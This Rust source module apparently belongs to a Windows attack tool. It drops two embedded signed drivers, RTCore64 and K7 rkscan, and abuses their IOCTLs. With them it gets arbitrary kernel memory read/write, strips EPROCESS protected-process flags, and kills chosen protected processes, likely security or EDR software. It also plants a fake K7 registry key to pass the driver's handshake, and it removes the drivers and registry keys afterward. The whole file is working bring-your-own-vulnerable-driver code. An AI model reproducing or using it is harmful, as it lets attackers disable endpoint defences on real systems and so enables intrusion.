use std::ffi::c_void;
use std::path::Path;

use winreg::enums::HKEY_LOCAL_MACHINE;
use winreg::RegKey;

use windows_sys::Win32::Foundation::{
    FreeLibrary, GetLastError, ERROR_PROCESS_IS_PROTECTED, GENERIC_READ, GENERIC_WRITE, HANDLE,
    INVALID_HANDLE_VALUE,
};
use windows_sys::Win32::Storage::FileSystem::{CreateFileW, OPEN_EXISTING};
use windows_sys::Win32::System::IO::DeviceIoControl;
use windows_sys::Win32::System::LibraryLoader::{GetProcAddress, LoadLibraryW};

use crate::sys::{
    delete_file_retry, load_driver, pid_alive, terminate_pid, wide, DriverService,
};

const RTCORE64_DRIVER: &[u8] = include_bytes!("../drivers/rtcore64.sys");
const K7_DRIVER: &[u8] = include_bytes!("../drivers/k7rkscan.sys");

const RTC_IOCTL_READ: u32 = 0x8000_2048;
const RTC_IOCTL_WRITE: u32 = 0x8000_204C;
const K7_IOCTL_HANDSHAKE: u32 = 0x0022_2008;
const K7_IOCTL_KILL: u32 = 0x0022_2018;
const K7_MAGIC: u32 = 0x7777_7777;
const K7_REG_KEY: &str = r"SOFTWARE\Wow6432Node\K7 Computing\K7TotalSecurity";
const K7_REG_PARENT: &str = r"SOFTWARE\Wow6432Node\K7 Computing";

#[repr(C)]
struct RtcMemory {
    pad0: [u8; 8],
    address: u64,
    pad1: [u8; 8],
    size: u32,
    value: u32,
    pad3: [u8; 16],
}

#[link(name = "ntdll")]
unsafe extern "system" {
    fn NtQuerySystemInformation(
        class: u32,
        info: *mut c_void,
        length: u32,
        return_length: *mut u32,
    ) -> i32;
}

#[repr(C)]
struct SystemModule {
    reserved1: usize,
    reserved2: usize,
    image_base: *mut c_void,
    image_size: u32,
    flags: u32,
    load_order_index: u16,
    init_order_index: u16,
    load_count: u16,
    path_length: u16,
    image_name: [u8; 256],
}

#[repr(C)]
struct SystemModuleInformation {
    count: u32,
    modules: [SystemModule; 1],
}

struct Offsets {
    ps_initial_system_process: u32,
    unique_process_id: u32,
    active_process_links: u32,
    protection: u32,
}

pub struct KillReport {
    pub cleared: usize,
    pub killed: Vec<u32>,
    pub failed: Vec<(u32, String)>,
}

fn open_device(path: &str) -> Result<HANDLE, String> {
    unsafe {
        let path_w = wide(path);
        let handle = CreateFileW(
            path_w.as_ptr(),
            GENERIC_READ | GENERIC_WRITE,
            0,
            std::ptr::null(),
            OPEN_EXISTING,
            0,
            std::ptr::null_mut(),
        );
        if handle == INVALID_HANDLE_VALUE || handle.is_null() {
            return Err(format!("open {path} failed (error {})", GetLastError()));
        }
        return Ok(handle);
    }
}

fn rtc_ioctl(device: HANDLE, code: u32, memory: &mut RtcMemory) -> Result<(), String> {
    unsafe {
        let mut returned = 0u32;
        let ok = DeviceIoControl(
            device,
            code,
            memory as *const RtcMemory as *const c_void,
            std::mem::size_of::<RtcMemory>() as u32,
            memory as *mut RtcMemory as *mut c_void,
            std::mem::size_of::<RtcMemory>() as u32,
            &mut returned,
            std::ptr::null_mut(),
        );
        if ok == 0 {
            return Err(format!("DeviceIoControl(0x{code:08x}) failed (error {})", GetLastError()));
        }
        return Ok(());
    }
}

fn rtc_read32(device: HANDLE, address: u64) -> Result<u32, String> {
    let mut request = RtcMemory {
        pad0: [0; 8],
        address,
        pad1: [0; 8],
        size: 4,
        value: 0,
        pad3: [0; 16],
    };
    rtc_ioctl(device, RTC_IOCTL_READ, &mut request)?;
    return Ok(request.value);
}

fn rtc_read64(device: HANDLE, address: u64) -> Result<u64, String> {
    let low = rtc_read32(device, address)? as u64;
    let high = rtc_read32(device, address.wrapping_add(4))? as u64;
    return Ok((high << 32) | low);
}

fn rtc_write8(device: HANDLE, address: u64, value: u8) -> Result<(), String> {
    let mut request = RtcMemory {
        pad0: [0; 8],
        address,
        pad1: [0; 8],
        size: 1,
        value: value as u32,
        pad3: [0; 16],
    };
    return rtc_ioctl(device, RTC_IOCTL_WRITE, &mut request);
}

fn export_address(module: *mut c_void, name: &[u8]) -> Result<usize, String> {
    let pointer = unsafe { GetProcAddress(module, name.as_ptr()) };
    return match pointer {
        Some(function) => Ok(function as usize),
        None => Err(format!(
            "GetProcAddress({}) failed",
            String::from_utf8_lossy(&name[..name.len().saturating_sub(1)])
        )),
    };
}

fn extract_export_offset(module: *mut c_void, name: &[u8], byte_offset: usize) -> Result<u32, String> {
    let address = export_address(module, name)?;
    let value = unsafe { std::ptr::read_unaligned((address + byte_offset) as *const u16) };
    if value == 0 || value > 0x3000 {
        return Err(format!(
            "unexpected offset 0x{value:x} in {}",
            String::from_utf8_lossy(&name[..name.len().saturating_sub(1)])
        ));
    }
    return Ok(value as u32);
}

fn discover_offsets_for_module(module: *mut c_void) -> Result<Offsets, String> {
    let ps_initial_system_process =
        (export_address(module, b"PsInitialSystemProcess\0")? - module as usize) as u32;
    let unique_process_id = extract_export_offset(module, b"PsGetProcessId\0", 3)?;
    let protection_a = extract_export_offset(module, b"PsIsProtectedProcess\0", 2)?;
    let protection_b = extract_export_offset(module, b"PsIsProtectedProcessLight\0", 2)?;
    if protection_a != protection_b {
        return Err(format!(
            "protection offset mismatch 0x{protection_a:x} vs 0x{protection_b:x}"
        ));
    }
    return Ok(Offsets {
        ps_initial_system_process,
        unique_process_id,
        active_process_links: unique_process_id + 8,
        protection: protection_a,
    });
}

fn discover_offsets() -> Result<Offsets, String> {
    unsafe {
        let name = wide("ntoskrnl.exe");
        let module = LoadLibraryW(name.as_ptr());
        if module.is_null() {
            return Err(format!("LoadLibraryW(ntoskrnl.exe) failed (error {})", GetLastError()));
        }
        let result = discover_offsets_for_module(module);
        FreeLibrary(module);
        return result;
    }
}

fn kernel_base() -> Result<u64, String> {
    unsafe {
        let mut size = 0u32;
        NtQuerySystemInformation(11, std::ptr::null_mut(), 0, &mut size);
        if size == 0 {
            return Err(String::from("NtQuerySystemInformation returned zero size"));
        }
        let mut buffer = vec![0u64; (size as usize + 7) / 8];
        let status = NtQuerySystemInformation(
            11,
            buffer.as_mut_ptr() as *mut c_void,
            (buffer.len() * 8) as u32,
            &mut size,
        );
        if status != 0 {
            return Err(format!("NtQuerySystemInformation failed (status 0x{:08x})", status as u32));
        }
        let info = &*(buffer.as_ptr() as *const SystemModuleInformation);
        if info.count == 0 {
            return Err(String::from("kernel module list is empty"));
        }
        return Ok(info.modules[0].image_base as usize as u64);
    }
}

fn clear_protection_session(device: HANDLE, targets: &[(u32, String)]) -> Result<usize, String> {
    let offsets = discover_offsets()?;
    let base = kernel_base()?;
    let system_eprocess = rtc_read64(
        device,
        base.wrapping_add(offsets.ps_initial_system_process as u64),
    )?;
    let mut current = system_eprocess;
    let mut cleared = 0usize;
    for _ in 0..8192 {
        let pid = rtc_read32(
            device,
            current.wrapping_add(offsets.unique_process_id as u64),
        )?;
        if targets.iter().any(|(target_pid, _)| *target_pid == pid) {
            let protection_address = current.wrapping_add(offsets.protection as u64);
            let protection = rtc_read32(device, protection_address)?;
            if (protection & 0xFF) != 0 {
                rtc_write8(device, protection_address, 0)?;
                let after = rtc_read32(device, protection_address)?;
                if (after & 0xFF) == 0 {
                    cleared += 1;
                }
            }
        }
        let link = rtc_read64(
            device,
            current.wrapping_add(offsets.active_process_links as u64),
        )?;
        let next = link.wrapping_sub(offsets.active_process_links as u64);
        if next == system_eprocess || next == 0 {
            break;
        }
        current = next;
    }
    return Ok(cleared);
}

fn clear_protection(driver_path: &Path, targets: &[(u32, String)]) -> Result<usize, String> {
    std::fs::write(driver_path, RTCORE64_DRIVER)
        .map_err(|err| format!("write RTCore64 failed: {err}"))?;
    let service = load_driver("WfLiveRtc64", driver_path)?;
    let outcome = match open_device(r"\\.\RTCore64") {
        Ok(device) => {
            let result = clear_protection_session(device, targets);
            unsafe {
                windows_sys::Win32::Foundation::CloseHandle(device);
            }
            result
        }
        Err(err) => Err(err),
    };
    service.unload();
    delete_file_retry(driver_path);
    return outcome;
}

fn set_k7_registry() -> Result<(), String> {
    let executable = std::env::current_exe().map_err(|err| format!("current_exe failed: {err}"))?;
    let directory = executable
        .parent()
        .ok_or_else(|| String::from("executable has no parent directory"))?;
    let base = directory.to_string_lossy().to_string();
    let hklm = RegKey::predef(HKEY_LOCAL_MACHINE);
    let (key, _) = hklm
        .create_subkey(K7_REG_KEY)
        .map_err(|err| format!("create K7 registry key failed: {err}"))?;
    key.set_value("DirProductBase", &base)
        .map_err(|err| format!("set K7 DirProductBase failed: {err}"))?;
    return Ok(());
}

fn cleanup_k7_registry() {
    let hklm = RegKey::predef(HKEY_LOCAL_MACHINE);
    let _ = hklm.delete_subkey(K7_REG_KEY);
    let _ = hklm.delete_subkey(K7_REG_PARENT);
    return;
}

fn k7_handshake(device: HANDLE) -> Result<(), String> {
    unsafe {
        let input = K7_MAGIC;
        let mut output = 0u32;
        let mut returned = 0u32;
        let ok = DeviceIoControl(
            device,
            K7_IOCTL_HANDSHAKE,
            &input as *const u32 as *const c_void,
            4,
            &mut output as *mut u32 as *mut c_void,
            4,
            &mut returned,
            std::ptr::null_mut(),
        );
        if ok == 0 {
            return Err(format!("K7 handshake failed (error {})", GetLastError()));
        }
        if output != 1 {
            return Err(format!("K7 handshake returned {output}"));
        }
        return Ok(());
    }
}

fn k7_kill(device: HANDLE, pid: u32) -> Result<(), String> {
    unsafe {
        let mut output = 0u32;
        let mut returned = 0u32;
        let ok = DeviceIoControl(
            device,
            K7_IOCTL_KILL,
            &pid as *const u32 as *const c_void,
            4,
            &mut output as *mut u32 as *mut c_void,
            4,
            &mut returned,
            std::ptr::null_mut(),
        );
        if ok == 0 {
            return Err(format!("K7 kill failed (error {})", GetLastError()));
        }
        return Ok(());
    }
}

fn k7_kill_session(device: HANDLE, targets: &[(u32, String)], report: &mut KillReport) -> Result<(), String> {
    k7_handshake(device)?;
    for (pid, name) in targets {
        if !pid_alive(*pid) {
            continue;
        }
        match k7_kill(device, *pid) {
            Ok(()) => {
                std::thread::sleep(std::time::Duration::from_millis(300));
                if pid_alive(*pid) {
                    crate::sys::log_err(&format!("[-] K7 kill did not stop {name} (PID {pid})"));
                } else if !report.killed.contains(pid) {
                    report.killed.push(*pid);
                    crate::sys::log(&format!("[+] Killed {name} (PID {pid})"));
                }
            }
            Err(err) => {
                let error = unsafe { GetLastError() };
                if error == ERROR_PROCESS_IS_PROTECTED {
                    crate::sys::log_err(&format!("[-] {name} (PID {pid}) is still PPL-protected"));
                } else {
                    crate::sys::log_err(&format!("[-] {name} (PID {pid}): {err}"));
                }
            }
        }
    }
    return Ok(());
}

fn kill_with_k7(driver_path: &Path, targets: &[(u32, String)], report: &mut KillReport) -> Result<(), String> {
    std::fs::write(driver_path, K7_DRIVER)
        .map_err(|err| format!("write K7 driver failed: {err}"))?;
    set_k7_registry()?;
    let service: DriverService = match load_driver("WfLiveK7", driver_path) {
        Ok(service) => service,
        Err(err) => {
            cleanup_k7_registry();
            delete_file_retry(driver_path);
            return Err(err);
        }
    };
    let outcome = match open_device(r"\\.\DosK7RKScnDrv") {
        Ok(device) => {
            let result = k7_kill_session(device, targets, report);
            unsafe {
                windows_sys::Win32::Foundation::CloseHandle(device);
            }
            result
        }
        Err(err) => Err(err),
    };
    service.unload();
    cleanup_k7_registry();
    delete_file_retry(driver_path);
    return outcome;
}

pub fn kill_processes(work_dir: &Path, targets: &[(u32, String)]) -> KillReport {
    let mut report = KillReport {
        cleared: 0,
        killed: Vec::new(),
        failed: Vec::new(),
    };
    if targets.is_empty() {
        return report;
    }
    let rtc_path = work_dir.join("rtcore64.sys");
    match clear_protection(&rtc_path, targets) {
        Ok(cleared) => {
            report.cleared = cleared;
            crate::sys::log(&format!("[+] Cleared EPROCESS protection on {cleared} process(es)"));
        }
        Err(err) => {
            crate::sys::log_err(&format!("[-] RTCore64 unprotect failed: {err}"));
        }
    }

    let k7_path = work_dir.join("k7rkscan.sys");
    if let Err(err) = kill_with_k7(&k7_path, targets, &mut report) {
        crate::sys::log_err(&format!("[-] K7 kill failed: {err}"));
    }

    for (pid, name) in targets {
        if !pid_alive(*pid) {
            continue;
        }
        match terminate_pid(*pid) {
            Ok(()) => {
                std::thread::sleep(std::time::Duration::from_millis(150));
                if !pid_alive(*pid) {
                    if !report.killed.contains(pid) {
                        report.killed.push(*pid);
                    }
                    crate::sys::log(&format!("[+] Terminated {name} (PID {pid})"));
                }
            }
            Err(_) => {}
        }
    }

    for (pid, name) in targets {
        if pid_alive(*pid) {
            report.failed.push((*pid, name.clone()));
        }
    }
    return report;
}
